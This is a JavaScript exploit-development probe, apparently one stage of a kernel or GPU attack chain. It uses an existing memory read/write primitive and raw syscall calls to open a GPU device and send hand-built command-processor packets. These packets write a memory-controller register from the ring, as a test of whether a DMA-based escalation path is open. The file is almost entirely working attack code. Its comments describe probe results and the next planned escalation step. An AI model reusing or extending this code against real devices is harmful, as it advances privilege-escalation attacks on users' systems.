// probe438 — does the CP accept a GMC register write from the ring?
//
// The follow-up audit showed probe437's tcIn=0x0ff00000 was the default 0x226e
// (no result), and that the whole GPU bridge reduces to one question: can the
// ring write GCVM_L2_CNTL 0x2840 and the context-1 identity aperture regs?
// The driver programs them from BAR5 MMIO, never from a ring. This probe writes
// 0x2840 = 0x00098701 (CONTEXT1 mode 3, empty window because 0x2852..57 are 0)
// via WRITE_DATA dst_sel=0, then copies 0x2840 back through COPY_DATA.
//
//   readback == 0x00098701  -> CP accepts GMC writes; context-1 identity is
//                              programmable -> Probe B (LOD DMA) is viable.
//   readback == 0x00080701  -> the CP write filter blocks GMC regs; the GPU
//                              bridge is closed at 0x80bffb10 / this packet.
//
// Rounds: 0 open | 1 copy 0x2840 | 2 read base | 3 write mode3 |
//         4 copy 0x2840 | 5 read after | 6 restore | 7 copy | 8 read restore
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let base = 0, after = 0, back = 0, w1 = -2, c1 = -2;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyreg(reg) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, reg);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function regwriteframe(reg, value) {
  zero(F);
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00100000);
  write32(F + 0x0c, reg);
  write32(F + 0x10, 0x00000000);
  write32(F + 0x14, value);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 9;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { copyreg(0x2840); return [FR('c0'), CL('cl1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) return [RD('r0'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 3) { regwriteframe(0x2840, 0x00098701); return [FR('w1'), RD('f1'), CL('cl3'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) { copyreg(0x2840); return [FR('c1'), CL('cl4'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 5) return [RD('r1'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 6) { regwriteframe(0x2840, 0x00080701); return [FR('wr'), RD('fr'), CL('cl6'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 7) { copyreg(0x2840); return [FR('c2'), CL('cl7'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  return [RD('r2'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 2) { base = Number((u64(ro) >> 8n) & 0xffffffffn); beacon('P438B', `base=0x${base.toString(16)}`); return false; }
  if (R === 3) { w1 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 5) { after = Number((u64(ro) >> 8n) & 0xffffffffn); beacon('P438W', `after=0x${after.toString(16)}|w=${w1}`); return false; }
  if (R === 8) { back = Number((u64(ro) >> 8n) & 0xffffffffn); beacon('P438R', `back=0x${back.toString(16)}`); return false; }
  return false;
}
function poc_finish() {
  beacon('P438', `base=0x${base.toString(16)}|after=0x${after.toString(16)}|back=0x${back.toString(16)}`);
}
